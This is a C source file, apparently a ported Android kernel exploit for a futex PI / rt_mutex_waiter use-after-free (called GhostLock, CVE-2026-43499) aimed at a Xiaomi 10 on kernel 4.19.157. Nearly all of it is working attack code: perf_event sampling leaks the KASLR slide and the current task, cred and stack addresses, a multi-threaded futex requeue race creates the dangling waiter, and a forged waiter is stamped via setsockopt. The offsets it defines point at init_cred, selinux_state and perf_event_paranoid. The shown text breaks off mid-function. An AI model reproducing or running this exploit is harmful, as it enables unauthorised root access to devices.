/*
 * gl12.c - GhostLock (CVE-2026-43499) on umi / 4.19.157
 *          dangling rt_mutex_waiter -> rb_erase_cached() -> 8 byte kernel write
 *
 * Ported from Repobor/ghostlock-cve-2026-43499-4.19-thyme (Xiaomi 10S)
 * Target: Xiaomi 10 (umi / SM8250), kernel 4.19.157-perf-g8e1dce01cadc
 *
 * Based on Apache-2.0 licensed work:
 *   - NebuSec/CyberMeowfia (original PoC)
 *   - Repobor/ghostlock-cve-2026-43499-4.19-thyme (4.19 port)
 *   - yijiacloud/ghostlock-cve-2026-43499-4.19-k40 (4.19 adaptation)
 *
 * Merged from:
 *   - GhostLock-umi-mi10 (timeout protection, stack leak fix, perf fallback)
 *   - Mi10Root/work/umi/gl_umi.c (31 probe modes, setresgid fix, stage_cleanup)
 */
#define _GNU_SOURCE
#include <dirent.h>
#include <errno.h>
#include <fcntl.h>
#include <linux/futex.h>
#include <linux/perf_event.h>
#include <netinet/in.h>
#include <pthread.h>
#include <sched.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/ioctl.h>
#include <sys/mman.h>
#include <sys/resource.h>
#include <sys/socket.h>
#include <sys/stat.h>
#include <sys/syscall.h>
#include <sys/types.h>
#include <sys/wait.h>
#include <stdarg.h>
#include <time.h>
#include <unistd.h>

#include "common.h"
#include "target.h"

/* ---- image offsets (kallsyms minus _text) ----
 * Source: umi OS1.0.7.0 boot.img symbols.txt (see targets/umi/target.h).
 * OFF_* 是 slide 无关的镜像内偏移; 运行时地址 = g_text + OFF_X。
 */
#define OFF_INIT_TASK     (SYM_INIT_TASK - KIMAGE_TEXT_BASE)
#define OFF_INIT_CRED     (SYM_INIT_CRED - KIMAGE_TEXT_BASE)
#define OFF_SELINUX_STATE (SYM_SELINUX_STATE - KIMAGE_TEXT_BASE)
#define OFF_INIT_STACK    (SYM_INIT_STACK - KIMAGE_TEXT_BASE)
#define OFF_SCHED_SETSCHED (SYM___SCHED_SETSCHEDULER - KIMAGE_TEXT_BASE)
#define OFF_SCHEDULE      (SYM___SCHEDULE - KIMAGE_TEXT_BASE)
#define OFF_PERF_PARANOID (SYM_SYSCTL_PERF_EVENT_PARANOID - KIMAGE_TEXT_BASE)
#define OFF_RND_VA_SPACE  (SYM_RND_VA_SPACE - KIMAGE_TEXT_BASE)
#define LEN_SCHED_SETSCHED LEN_SCHED_SETSCHEDULER

/* ---- global state ---- */
static uint64_t g_text, g_cur;
static uint64_t g_pc, g_right, g_lock, g_task;
static uint64_t g_fake_lock, g_zero_val, g_zero_tgt, g_my_cred;
static int g_probe;

struct fset { int L, L2, M1, M2, Bf, K; volatile int cl_req, cl_done, cl_ret; };
static struct fset *g_fs;
static int g_sock;

static volatile int g_h_locked, g_h_unlock;
static volatile int g_t1_go, g_t1_owns_l, g_t1_blocked_m1;
static volatile int g_t2_go, g_t2_owns_m1, g_t2_done, g_t2_ret;
static volatile int g_w_owns_bf, g_w_owns_m2, g_w_queued, g_w_returned, g_w_ret;
static volatile int g_stamp_go, g_w_stamped, g_stamp_ret;
static volatile int g_hb_go, g_hb_started, g_hb_ret, g_hb_done;
static volatile int g_tid_w, g_tid_hb, g_tid_t1, g_tid_t2, g_t1_ret, g_t1_done;
static volatile uint64_t g_stack_base;

static int tid_of(void) { return (int)syscall(SYS_gettid); }

static void mark(const char *s)
{
    int fd = open(LOG_PATH, O_WRONLY | O_CREAT | O_APPEND, 0644);
    if (fd < 0) return;
    write(fd, s, strlen(s));
    write(fd, "\n", 1);
    fsync(fd);
    close(fd);
}

/* fsync'd formatted mark — survives panic (unlike stdout, which is
 * page-cache only).  Used for diagnostics that must outlive a crash. */
static void markf(const char *fmt, ...)
{
    char b[256];
    va_list ap;
    va_start(ap, fmt);
    vsnprintf(b, sizeof(b), fmt, ap);
    va_end(ap);
    mark(b);
}

static void ms(int n)
{
    struct timespec ts;
    ts.tv_sec = n / 1000;
    ts.tv_nsec = (long)(n % 1000) * 1000000L;
    nanosleep(&ts, NULL);
}

static void waitv(volatile int *p) { while (!*p) sched_yield(); }

static int waitms(volatile int *p, int lim)
{
    for (int i = 0; i < lim; i++) { if (*p) return 1; ms(1); }
    return *p ? 1 : 0;
}

static int fut(int *u, int op, int val, void *to, int *u2, int v3)
{
    long r;
    errno = 0;
    r = syscall(SYS_futex, u, op, val, to, u2, v3);
    return (r < 0) ? -errno : (int)r;
}

static int lock_pi(int *u)
{
    return fut(u, FUTEX_LOCK_PI | FUTEX_PRIVATE_FLAG, 0, NULL, NULL, 0);
}

static int lock_pi_to(int *u, long ms_to)
{
    struct timespec ts;
    clock_gettime(CLOCK_REALTIME, &ts);
    ts.tv_sec += ms_to / 1000;
    ts.tv_nsec += (ms_to % 1000) * 1000000L;
    if (ts.tv_nsec >= 1000000000L) { ts.tv_sec++; ts.tv_nsec -= 1000000000L; }
    return fut(u, FUTEX_LOCK_PI | FUTEX_PRIVATE_FLAG, 0, &ts, NULL, 0);
}

static int unlock_pi(int *u)
{
    return fut(u, FUTEX_UNLOCK_PI | FUTEX_PRIVATE_FLAG, 0, NULL, NULL, 0);
}

static int cmp_requeue_pi(int *u, int *u2)
{
    return fut(u, FUTEX_CMP_REQUEUE_PI | FUTEX_PRIVATE_FLAG, 1,
               (void *)(uintptr_t)1, u2, 0);
}

/* ------- dangling pi_blocked_on cleanup ------- */
static void dangle_drop(struct fset *fs)
{
    int req = fs->cl_req;
    fs->cl_ret = lock_pi_to(&fs->K, CL_TIMEOUT_MS);
    __sync_synchronize();
    fs->cl_done = req;
    __sync_synchronize();
}

static int stage_cleanup(struct fset *fs)
{
    int req, i, r;
    char b[48];

    if (!g_w_returned) return 0;
    r = lock_pi(&fs->K);
    if (r) { mark("cal-hold-ep"); return 1; }
    req = fs->cl_done + 1;
    __sync_synchronize();
    fs->cl_req = req;
    __sync_synchronize();
    for (i = 0; i < 3000 && fs->cl_done != req; i++) ms(1);
    unlock_pi(&fs->K);
    if (fs->cl_done != req) { mark("cal-noack"); return 2; }
    snprintf(b, sizeof(b), "cal-ret=%d", fs->cl_ret);
    mark(b);
    return (fs->cl_ret == -ETIMEDOUT) ? 0 : 3;
}

/* ---------------- perf: KASLR slide + current ------------------------ */

struct prec { uint64_t ip, sp, x8, x19, x20, x25; };

static int perf_open(int pid)
{
    struct perf_event_attr pe;
    int fd;
    memset(&pe, 0, sizeof(pe));
    pe.type = PERF_TYPE_SOFTWARE;
    pe.size = sizeof(pe);
    pe.config = PERF_COUNT_SW_CPU_CLOCK;
    pe.sample_period = 300;
    pe.sample_type = PERF_SAMPLE_IP | PERF_SAMPLE_REGS_INTR;
    pe.sample_regs_intr = (1ULL << 33) - 1;
    pe.wakeup_events = 64;
    pe.exclude_user = 1;
    pe.exclude_hv = 1;
    pe.disabled = 1;
    fd = (int)syscall(__NR_perf_event_open, &pe, pid, -1, -1, 0);
    if (fd < 0 && getenv("G12_DEBUG")) {
        printf("[perf_open] v1: pid=%d errno=%d size=%u sample_type=0x%llx regs=0x%llx\n",
               pid, errno, pe.size, (unsigned long long)pe.sample_type,
               (unsigned long long)pe.sample_regs_intr);
        /* try with only SP (bit 31) instead of all regs */
        pe.sample_regs_intr = 1ULL << 31;
        fd = (int)syscall(__NR_perf_event_open, &pe, pid, -1, -1, 0);
        printf("[perf_open] v2 (SP only): fd=%d errno=%d\n", fd, errno);
        if (fd >= 0) { pe.sample_regs_intr = (1ULL << 33) - 1; return fd; }
        /* try IP only (no regs) */
        pe.sample_type = PERF_SAMPLE_IP;
        pe.sample_regs_intr = 0;
        fd = (int)syscall(__NR_perf_event_open, &pe, pid, -1, -1, 0);
        printf("[perf_open] v3 (IP only): fd=%d errno=%d\n", fd, errno);
    }
    return fd;
}

static int perf_open_cs(int pid)
{
    struct perf_event_attr pe;
    memset(&pe, 0, sizeof(pe));
    pe.type = PERF_TYPE_SOFTWARE;
    pe.size = sizeof(pe);
    pe.config = PERF_COUNT_SW_CONTEXT_SWITCHES;
    pe.sample_period = 1;
    pe.sample_type = PERF_SAMPLE_IP | PERF_SAMPLE_REGS_INTR;
    pe.sample_regs_intr = (1ULL << 33) - 1;
    pe.wakeup_events = 8;
    pe.exclude_user = 1;
    pe.exclude_hv = 1;
    pe.disabled = 1;
    return (int)syscall(__NR_perf_event_open, &pe, pid, -1, -1, 0);
}

/* umi variant: PERF_SAMPLE_REGS_INTR rejected -> IP-only fallback.
 * Without regs, we cannot leak `current` from registers.
 * Returns n samples with ip only (x19/x20/x25 = 0). */
static int perf_open_iponly(int pid)
{
    struct perf_event_attr pe;
    memset(&pe, 0, sizeof(pe));
    pe.type = PERF_TYPE_SOFTWARE;
    pe.size = sizeof(pe);
    pe.config = PERF_COUNT_SW_CPU_CLOCK;
    pe.sample_period = 300;
    pe.sample_type = PERF_SAMPLE_IP;
    pe.wakeup_events = 64;
    pe.exclude_user = 1;
    pe.exclude_hv = 1;
    pe.disabled = 1;
    return (int)syscall(__NR_perf_event_open, &pe, pid, 0, -1, 0);
}

/* --------------------------------------------------------------------- */
/* leak helpers                                                           */

static int collect_cs(struct prec *out, int max, long it)
{
    int fd = perf_open_cs(0);
    size_t data_sz = 1 << 20;
    void *base;
    int n = 0;

    if (fd < 0) { printf("[!] perf cs open errno=%d\n", errno); return 0; }
    base = mmap(NULL, data_sz + 4096, PROT_READ | PROT_WRITE, MAP_SHARED, fd, 0);
    if (base == MAP_FAILED) { printf("[!] perf cs mmap errno=%d\n", errno); close(fd); return 0; }
    ioctl(fd, PERF_EVENT_IOC_RESET, 0);
    ioctl(fd, PERF_EVENT_IOC_ENABLE, 0);
    for (long i = 0; i < it; i++) syscall(SYS_sched_yield);
    ioctl(fd, PERF_EVENT_IOC_DISABLE, 0);
    {
        struct perf_event_mmap_page *meta = base;
        unsigned char *data = (unsigned char *)base + 4096;
        uint64_t head = meta->data_head, tail = meta->data_tail;
        __sync_synchronize();
        while (tail < head && n < max) {
            struct perf_event_header hdr;
            size_t off = tail % data_sz;
            memcpy(&hdr, data + off, sizeof(hdr));
            if (hdr.size < sizeof(hdr) || tail + hdr.size > head) break;
            if (hdr.type == PERF_RECORD_SAMPLE) {
                unsigned char *p = data + off + sizeof(hdr);
                uint64_t regs[33];
                memcpy(&out[n].ip, p, 8);
                p += 16;
                memcpy(regs, p, sizeof(regs));
                out[n].sp = regs[31];
                out[n].x8 = regs[8];
                out[n].x19 = regs[19];
                out[n].x20 = regs[20];
                out[n].x25 = regs[25];
                n++;
            }
            tail += hdr.size;
        }
        meta->data_tail = tail;
    }
    munmap(base, data_sz + 4096);
    close(fd);
    return n;
}

static int collect(struct prec *out, int max, int mode)
{
    int fd = perf_open(0);
    int has_regs = (fd >= 0);
    size_t data_sz = 4096 * 1024;
    void *base;
    uint64_t head, tail;
    int n = 0;

    if (fd < 0) {
        fd = perf_open_iponly(0);
        has_regs = 0;
        if (fd < 0) { printf("[!] perf_event_open errno=%d\n", errno); return 0; }
        if (getenv("G12_DEBUG")) printf("[collect] using IP-only mode\n");
    }
    base = mmap(NULL, data_sz + 4096, PROT_READ | PROT_WRITE, MAP_SHARED, fd, 0);
    if (base == MAP_FAILED) { printf("[!] perf mmap errno=%d\n", errno); close(fd); return 0; }
    ioctl(fd, PERF_EVENT_IOC_RESET, 0);
    ioctl(fd, PERF_EVENT_IOC_ENABLE, 0);

    if (mode == 0) {
        for (long i = 0; i < 400000L; i++) syscall(SYS_getppid);
    } else if (mode == 4) {
        /* every iteration walks cred: a sample right after
         * `ldr x8, [x8, #0x7e8]` leaves the cred pointer in x8 */
        for (long i = 0; i < 400000L; i++) {
            switch (i & 3) {
            case 0: syscall(SYS_getuid); break;
            case 1: syscall(SYS_geteuid); break;
            case 2: syscall(SYS_getgid); break;
            default: syscall(SYS_getegid); break;
            }
        }
    } else if (mode == 2) {
        struct timespec ts;
        ts.tv_sec = 0;
        ts.tv_nsec = 1000;
        for (long i = 0; i < 20000L; i++) syscall(SYS_nanosleep, &ts, NULL);
    } else {
        struct sched_param sp;
        memset(&sp, 0, sizeof(sp));
        for (long i = 0; i < 60000L; i++)
            sched_setscheduler(0, (i & 1) ? SCHED_BATCH : SCHED_NORMAL, &sp);
    }

    ioctl(fd, PERF_EVENT_IOC_DISABLE, 0);
    {
        struct perf_event_mmap_page *meta = base;
        unsigned char *data = (unsigned char *)base + 4096;
        head = meta->data_head;
        __sync_synchronize();
        tail = meta->data_tail;
        while (tail < head && n < max) {
            struct perf_event_header hdr;
            size_t off = tail % data_sz;
            memcpy(&hdr, data + off, sizeof(hdr));
            if (hdr.size < sizeof(hdr) || tail + hdr.size > head) break;
            if (hdr.type == PERF_RECORD_SAMPLE) {
                unsigned char *p = data + off + sizeof(hdr);
                memcpy(&out[n].ip, p, 8);
                if (has_regs) {
                    p += 16;
                    uint64_t regs[33];
                    memcpy(regs, p, sizeof(regs));
                    out[n].sp = regs[31];
                    out[n].x8 = regs[8];
                    out[n].x19 = regs[19];
                    out[n].x20 = regs[20];
                    out[n].x25 = regs[25];
                } else {
                    out[n].sp = out[n].x8 = out[n].x19 = out[n].x20 = out[n].x25 = 0;
                }
                n++;
            }
            tail += hdr.size;
        }
        meta->data_tail = tail;
    }
    munmap(base, data_sz + 4096);
    close(fd);
    return n;
}

static int leak_slide(void)
{
    /* One anchor, deliberately the lowest observed hot instruction
     * (el0_svc_common+0x48, umi OS1.0.7.0).  With a 2 MiB-aligned slide every
     * sample whose static offset falls in [0x19d40, 0x219d40) votes for the
     * true slide.  Additional higher anchors would send every sample below
     * them to slide-2MiB and drown that vote out (observed on umi — thyme's
     * 6-offset list is NOT umi-safe). */
    static const uint64_t hot[] = { 0x19d40ULL };
    enum { N = 60000 };
    struct prec *rs = calloc(N, sizeof(*rs));
    uint64_t cand[256];
    int cnt[256];
    int nc = 0, best = 0, i, k, h;
    uint64_t bs = 0;
    int nhot = (int)(sizeof(hot) / sizeof(hot[0]));
    int n = collect(rs, N, 0);

    if (n < 50) { free(rs); printf("[!] too few samples (%d)\n", n); return 0; }
    for (i = 0; i < n; i++) {
        for (h = 0; h < nhot; h++) {
            uint64_t c = (rs[i].ip - KIMAGE_TEXT_BASE - hot[h]) & ~0x1fffffULL;
            for (k = 0; k < nc; k++) if (cand[k] == c) break;
            if (k == nc) { if (nc >= 256) continue; cand[nc] = c; cnt[nc] = 0; nc++; }
            cnt[k]++;
            if (cnt[k] > best) { best = cnt[k]; bs = c; }
        }
    }
    free(rs);
    {
        int rank;
        printf("[slide] n=%d candidates=%d top:", n, nc);
        for (rank = 0; rank < 6 && rank < nc; rank++) {
            int bi = -1, bc = -1;
            for (k = 0; k < nc; k++)
                if (cnt[k] > bc) { bc = cnt[k]; bi = k; }
            if (bi < 0) break;
            printf(" 0x%llx x%d", (unsigned long long)cand[bi], bc);
            cnt[bi] = -1;
        }
        printf("\n");
    }
    if (best < 8) { printf("[!] slide undetermined (best=%d of %d)\n", best, n); return 0; }
    g_text = KIMAGE_TEXT_BASE + bs;
    printf("[+] kaslr slide=0x%llx text=0x%llx score=%d/%d\n",
           (unsigned long long)bs, (unsigned long long)g_text, best, n);
    return 1;
}

static int leak_current(void)
{
    enum { N = 80000 };
    struct prec *rs = calloc(N, sizeof(*rs));
    uint64_t vals[64];
    int cnt[64];
    int nv = 0, i, k, n, best = 0, in_func = 0;
    uint64_t bv = 0;
    uint64_t lo = g_text + OFF_SCHED_SETSCHED;
    uint64_t hi = lo + LEN_SCHED_SETSCHED;

    n = collect(rs, N, 1);
    for (i = 0; i < n; i++) {
        uint64_t v = rs[i].x19;
        if (rs[i].ip < lo || rs[i].ip >= hi) continue;
        in_func++;
        if ((v >> 40) != 0xffffffULL || (v & 7)) continue;
        for (k = 0; k < nv; k++) if (vals[k] == v) break;
        if (k == nv) { if (nv >= 64) continue; vals[nv] = v; cnt[nv] = 0; nv++; }
        cnt[k]++;
        if (cnt[k] > best) { best = cnt[k]; bv = vals[k]; }
    }
    free(rs);
    if (!bv || best < 3) {
        printf("[!] current leak failed (n=%d in_func=%d best=%d)\n", n, in_func, best);
        return 0;
    }
    g_cur = bv;
    printf("[+] current=0x%llx hits=%d/%d\n", (unsigned long long)g_cur, best, in_func);
    return 1;
}

static int leak_current_v2(void)
{
    enum { N = 150000 };
    struct prec *rs = calloc(N, sizeof(*rs));
    uint64_t vals[64];
    int cnt[64];
    int nv = 0, i, k, n, best = 0, in_func = 0, agree = 0;
    uint64_t bv = 0;
    uint64_t lo = g_text + OFF_SCHEDULE;
    uint64_t hi = lo + 0x600;  /* widen: __schedule + preempt paths */

    n = collect(rs, N, 2);

    /* Debug: show sample IPs and histogram */
    if (getenv("G12_DEBUG")) {
        printf("[debug] n=%d, text=0x%llx\n", n, (unsigned long long)g_text);
        printf("[debug] looking for __schedule at text+0x%llx..text+0x%llx\n",
               (unsigned long long)OFF_SCHEDULE, (unsigned long long)(OFF_SCHEDULE + 0x600));

        /* histogram of image-relative offsets */
        uint64_t ips[128];
        int ic[128];
        int ni = 0;
        for (i = 0; i < n; i++) {
            uint64_t off = rs[i].ip - g_text;
            if (off > 0x4000000ULL) continue;
            for (k = 0; k < ni; k++) if (ips[k] == off) break;
            if (k == ni) { if (ni >= 128) continue; ips[ni] = off; ic[ni] = 0; ni++; }
            ic[k]++;
        }
        /* sort by count descending */
        for (k = 0; k < ni; k++)
            for (i = k + 1; i < ni; i++)
                if (ic[i] > ic[k]) {
                    uint64_t t = ips[k]; int c = ic[k];
                    ips[k] = ips[i]; ic[k] = ic[i]; ips[i] = t; ic[i] = c;
                }
        printf("[hist] top image offsets:\n");
        for (k = 0; k < ni && k < 30; k++)
            printf("   0x%08llx x%d\n", (unsigned long long)ips[k], ic[k]);

        /* show samples near __schedule */
        printf("[near-schedule] samples with ip in [lo-0x1000, hi+0x1000]:\n");
        int shown = 0;
        for (i = 0; i < n && shown < 10; i++) {
            uint64_t off = rs[i].ip - g_text;
            if (off + 0x1000 >= OFF_SCHEDULE && off <= OFF_SCHEDULE + 0x1600) {
                printf("  ip=+0x%llx x25=0x%llx x20=0x%llx\n",
                       (unsigned long long)off,
                       (unsigned long long)rs[i].x25, (unsigned long long)rs[i].x20);
                shown++;
            }
        }
    }

    for (i = 0; i < n; i++) {
        uint64_t v;
        if (rs[i].ip < lo || rs[i].ip >= hi) continue;
        in_func++;
        v = rs[i].x25;
        if (rs[i].x20 == v && rs[i].ip >= lo + 0x64) agree++;
        if ((v >> 40) != 0xffffffULL || (v & 7)) continue;
        for (k = 0; k < nv; k++) if (vals[k] == v) break;
        if (k == nv) { if (nv >= 64) continue; vals[nv] = v; cnt[nv] = 0; nv++; }
        cnt[k]++;
        if (cnt[k] > best) { best = cnt[k]; bv = vals[k]; }
    }
    free(rs);
    if (!bv || best < 3) {
        printf("[!] current v2 failed (n=%d in_func=%d best=%d)\n", n, in_func, best);
        return 0;
    }
    printf("[+] current=0x%llx (__schedule x25, hits=%d/%d, x25==x20 %d)\n",
           (unsigned long long)bv, best, in_func, agree);
    g_cur = bv;
    return 1;
}

/* __arm64_sys_getuid loads current->cred into x8 (mrs sp_el0 / ldr x8,[x8,#0x7e8]);
 * a sample on the two instructions that follow still carries that pointer in x8.
 * Windows are umi OS1.0.7.0 __arm64_sys_getuid/geteuid/getgid/getegid offsets
 * (the `ldr x8, [x8, #0x7e8]` +1 instruction), measured from boot.img vmlinux. */
static uint64_t leak_cred(void)
{
    enum { N = 120000, NW = 8 };
    static const uint64_t win[NW] = { 0x5b924ULL, 0x5b928ULL, 0x5b944ULL,
                                      0x5b948ULL, 0x5b964ULL, 0x5b968ULL,
                                      0x5b984ULL, 0x5b988ULL };
    struct prec *rs = calloc(N, sizeof(*rs));
    uint64_t vals[64];
    int cnt[64];
    int nv = 0, i, k, w, n, best = 0, hits = 0;
    uint64_t bv = 0;

    if (!rs) return 0;
    n = collect(rs, N, 4);
    for (i = 0; i < n; i++) {
        uint64_t off = rs[i].ip - g_text, v;
        int m = 0;
        for (w = 0; w < NW; w++) if (off == win[w]) m = 1;
        if (!m) continue;
        hits++;
        v = rs[i].x8;
        if ((v >> 40) != 0xffffffULL || (v & 7)) continue;
        for (k = 0; k < nv; k++) if (vals[k] == v) break;
        if (k == nv) { if (nv >= 64) continue; vals[nv] = v; cnt[nv] = 0; nv++; }
        cnt[k]++;
        if (cnt[k] > best) { best = cnt[k]; bv = vals[k]; }
    }
    free(rs);
    printf("[cred] n=%d hits=%d best=%d cred=0x%llx\n",
           n, hits, best, (unsigned long long)bv);
    return bv;
}

/* One sample per context switch of this thread (SW_CONTEXT_SWITCHES event):
 * the recorded IP is inside __schedule, where current lives in x25
 * (mrs sp_el0).  This is the proven umi/thyme v3 — the earlier adaptive
 * CPU_CLOCK-anchor rewrite was dropped: the nanosleep/yield histograms peak
 * in a 2 MB symbol-less gap (0xffffff8009600000-0x9800000), so an anchor
 * window there is meaningless. */
static int leak_current_v3(void)
{
    enum { N = 8192 };
    struct prec *rs = calloc(N, sizeof(*rs));
    uint64_t vals[64];
    int cnt[64];
    int nv = 0, i, k, n, best = 0, in_func = 0, agree = 0;
    uint64_t bv = 0;
    uint64_t lo = g_text + OFF_SCHEDULE;
    uint64_t hi = lo + 0x600;

    n = collect_cs(rs, N, 4000);
    if (getenv("G12_HIST")) {
        printf("[cs] n=%d\n", n);
        for (i = 0; i < n && i < 12; i++)
            printf("   ip=+0x%llx x19=0x%llx x20=0x%llx x25=0x%llx\n",
                   (unsigned long long)(rs[i].ip - g_text),
                   (unsigned long long)rs[i].x19,
                   (unsigned long long)rs[i].x20,
                   (unsigned long long)rs[i].x25);
    }
    for (i = 0; i < n; i++) {
        uint64_t v;
        if (rs[i].ip < lo || rs[i].ip >= hi) continue;
        in_func++;
        v = rs[i].x25;
        if (rs[i].x20 == v) agree++;
        if ((v >> 40) != 0xffffffULL || (v & 7)) continue;
        if (v >= g_text && v < g_text + 0x4000000ULL) continue;  /* text ptr */
        for (k = 0; k < nv; k++) if (vals[k] == v) break;
        if (k == nv) { if (nv >= 64) continue; vals[nv] = v; cnt[nv] = 0; nv++; }
        cnt[k]++;
        if (cnt[k] > best) { best = cnt[k]; bv = vals[k]; }
    }
    free(rs);
    if (!bv || best < 5) {
        printf("[!] current v3 failed (n=%d in_func=%d best=%d)\n", n, in_func, best);
        return 0;
    }
    printf("[+] current=0x%llx (cs x25, hits=%d/%d, x25==x20 %d)\n",
           (unsigned long long)bv, best, in_func, agree);
    g_cur = bv;
    return 1;
}

/* ---------------- threads ------------------------------------------- */

static void *h_thr(void *a)
{
    (void)a;
    lock_pi(&g_fs->L);
    g_h_locked = 1;
    __sync_synchronize();
    waitv(&g_h_unlock);
    unlock_pi(&g_fs->L);
    return NULL;
}

static void *t1_thr(void *a)
{
    (void)a;
    g_tid_t1 = tid_of();
    waitv(&g_t1_go);
    lock_pi(&g_fs->L);
    g_t1_owns_l = 1;
    __sync_synchronize();
    ms(20);
    g_t1_blocked_m1 = 1;
    __sync_synchronize();
    g_t1_ret = lock_pi(&g_fs->M1);
    g_t1_done = 1;
    __sync_synchronize();
    return NULL;
}

static void *t2_thr(void *a)
{
    (void)a;
    g_tid_t2 = tid_of();
    waitv(&g_t2_go);
    lock_pi(&g_fs->M1);
    g_t2_owns_m1 = 1;
    __sync_synchronize();
    ms(20);
    g_t2_ret = lock_pi_to(&g_fs->M2, T2_TIMEOUT_MS);
    g_t2_done = 1;
    __sync_synchronize();
    return NULL;
}

static void stamp_waiter(void)
{
    unsigned char buf[0x108];
    int r;

    memset(buf, 0, sizeof(buf));
    *(uint16_t *)(buf + 0x08) = AF_INET;    /* gsr_group family  */
    *(uint16_t *)(buf + 0x88) = AF_INET;    /* gsr_source family */

    *(uint64_t *)(buf + STAMP_OFF(W_PC))    = g_pc;
    *(uint64_t *)(buf + STAMP_OFF(W_RIGHT)) = g_right;
    *(uint64_t *)(buf + STAMP_OFF(W_LEFT))  = 0;
    *(uint64_t *)(buf + STAMP_OFF(W_TASK))  = g_task;
    *(uint64_t *)(buf + STAMP_OFF(W_LOCK))  = g_lock;
    *(uint32_t *)(buf + STAMP_OFF(W_PRIO))  = 111;
    *(uint64_t *)(buf + STAMP_OFF(W_DLINE)) = 0;

    errno = 0;
    r = setsockopt(g_sock, IPPROTO_IP, MCAST_BLOCK_SOURCE, buf, sizeof(buf));
    g_stamp_ret = (r < 0) ? -errno : r;
}

/* W samples *itself* while looping a syscall, so the recorded sp values are
 * kernel-stack addresses of this thread.  The deepest sample (lowest sp)
 * tells us where the 16 KiB vmap stack is still unused — guaranteed-zero
 * memory we can point the forged rt_mutex at (proven umi approach; a
 * majority-vote block base was tried and dropped).
 *
 * BUG FIX (2026-12-05): perf_event_open(pid=0) samples ALL threads, and
 * CPU_CLOCK interrupts can land in IRQ/exception context where sp is the
 * per-CPU IRQ stack (below KIMAGE_TEXT_BASE, ~0xffffff8008080000).  The
 * min-SP picks the IRQ stack block instead of W's vmap stack
 * (~0xffffff8010c20000), and the stamp misses W's waiter entirely.
 * Two fixes:
 *   1. perf_event_open(pid=g_tid_w) — per-thread event, so only W's own
 *      samples are recorded (no IRQ contamination from other threads).
 *   2. Filter sp < KIMAGE_TEXT_BASE — even per-thread, an IRQ can interrupt
 *      W while it's in a syscall; the IRQ stack is below the kernel image.
 *      Discard any sample whose sp is below the kernel text base.
 */
static int collect_sp(struct prec *out, int max, int tid)
{
    int fd = perf_open(tid);
    int has_regs = (fd >= 0);
    size_t data_sz = 4096 * 1024;
    void *base;
    int n = 0;

    if (fd < 0) {
        fd = perf_open_iponly(tid);
        has_regs = 0;
        if (fd < 0) { printf("[!] perf_event_open errno=%d\n", errno); return 0; }
        if (getenv("G12_DEBUG")) printf("[collect_sp] IP-only mode\n");
    }
    base = mmap(NULL, data_sz + 4096, PROT_READ | PROT_WRITE, MAP_SHARED, fd, 0);
    if (base == MAP_FAILED) { printf("[!] perf mmap errno=%d\n", errno); close(fd); return 0; }
    ioctl(fd, PERF_EVENT_IOC_RESET, 0);
    ioctl(fd, PERF_EVENT_IOC_ENABLE, 0);

    for (long i = 0; i < 400000L; i++) syscall(SYS_getppid);

    ioctl(fd, PERF_EVENT_IOC_DISABLE, 0);
    {
        struct perf_event_mmap_page *meta = base;
        unsigned char *data = (unsigned char *)base + 4096;
        uint64_t head = meta->data_head, tail = meta->data_tail;
        __sync_synchronize();
        while (tail < head && n < max) {
            struct perf_event_header hdr;
            size_t off = tail % data_sz;
            memcpy(&hdr, data + off, sizeof(hdr));
            if (hdr.size < sizeof(hdr) || tail + hdr.size > head) break;
            if (hdr.type == PERF_RECORD_SAMPLE) {
                unsigned char *p = data + off + sizeof(hdr);
                memcpy(&out[n].ip, p, 8);
                if (has_regs) {
                    p += 16;
                    uint64_t regs[33];
                    memcpy(regs, p, sizeof(regs));
                    out[n].sp = regs[31];
                    out[n].x8 = regs[8];
                    out[n].x19 = regs[19];
                    out[n].x20 = regs[20];
                    out[n].x25 = regs[25];
                } else {
                    out[n].sp = out[n].x8 = out[n].x19 = out[n].x20 = out[n].x25 = 0;
                }
                n++;
            }
            tail += hdr.size;
        }
        meta->data_tail = tail;
    }
    munmap(base, data_sz + 4096);
    close(fd);
    return n;
}

static void leak_own_stack(void)
{
    enum { NS = 8192 };
    struct prec *rs = malloc(NS * sizeof(*rs));
    uint64_t lo = ~0ULL;
    int n, i, ok = 0;

    if (!rs) return;
    /* Use per-thread perf event (pid=g_tid_w) to reduce IRQ contamination */
    n = collect_sp(rs, NS, g_tid_w);
    for (i = 0; i < n; i++) {
        uint64_t sp = rs[i].sp;
        if ((sp >> 40) != 0xffffffULL) continue;
        /* Filter out IRQ/exception stacks: they live below KIMAGE_TEXT_BASE.
         * W's vmap stack is above the kernel image (vmalloc region). */
        if (sp < KIMAGE_TEXT_BASE) continue;
        if (sp < lo) lo = sp;
        ok++;
    }
    free(rs);
    if (ok < 16 || lo == ~0ULL) {
        printf("[!] W stack leak failed (n=%d ok=%d lo=0x%llx)\n", n, ok, (unsigned long long)lo);
        return;
    }
    g_stack_base = lo & ~0x3fffULL;
    printf("[+] W stack: n=%d ok=%d lo_sp=0x%llx base=0x%llx\n",
           n, ok, (unsigned long long)lo, (unsigned long long)g_stack_base);
}

static void *w_thr(void *a)
{
    struct fset *fs = g_fs;
    int r;
    (void)a;
    g_tid_w = tid_of();
    leak_own_stack();
    __sync_synchronize();
    lock_pi(&fs->Bf);
    g_w_owns_bf = 1;
    __sync_synchronize();
    lock_pi(&fs->M2);
    g_w_owns_m2 = 1;
    __sync_synchronize();

    waitv(&g_w_queued);
    r = fut(&fs->L2, FUTEX_WAIT_REQUEUE_PI | FUTEX_PRIVATE_FLAG, 0, NULL, &fs->L, 0);
    g_w_ret = r;
    g_w_returned = 1;
    __sync_synchronize();

    if (!waitms(&g_stamp_go, 5000)) { printf("[!] w_thr: stamp_go timeout\n"); return NULL; }
    stamp_waiter();
    g_w_stamped = 1;
    __sync_synchronize();

    /* BARE SPIN — no syscalls after the stamp.
     *
     * markf() does open/write/fsync/close and dangle_drop() does lock_pi_to()
     * (futex syscall).  Each syscall pushes kernel stack frames deeper than
     * WAITER_DEPTH (0x328), clobbering the stamped waiter.  The upstream
     * thyme project's w_thr ends with a bare for(;;) __sync_synchronize()
     * for the same reason.
     *
     * W holds Bf+M2 forever and its L waiter is dangling — nothing to clean up.
     * All diagnostic marks go in run_stage (different thread, different stack). */
    for (;;) __sync_synchronize();
    return NULL;
}

static void *hb_thr(void *a)
{
    (void)a;
    g_tid_hb = tid_of();
    if (!waitms(&g_hb_go, 5000)) { printf("[!] hb_thr: hb_go timeout\n"); return NULL; }
    g_hb_started = 1;
    __sync_synchronize();
    g_hb_ret = lock_pi(&g_fs->Bf);
    g_hb_done = 1;
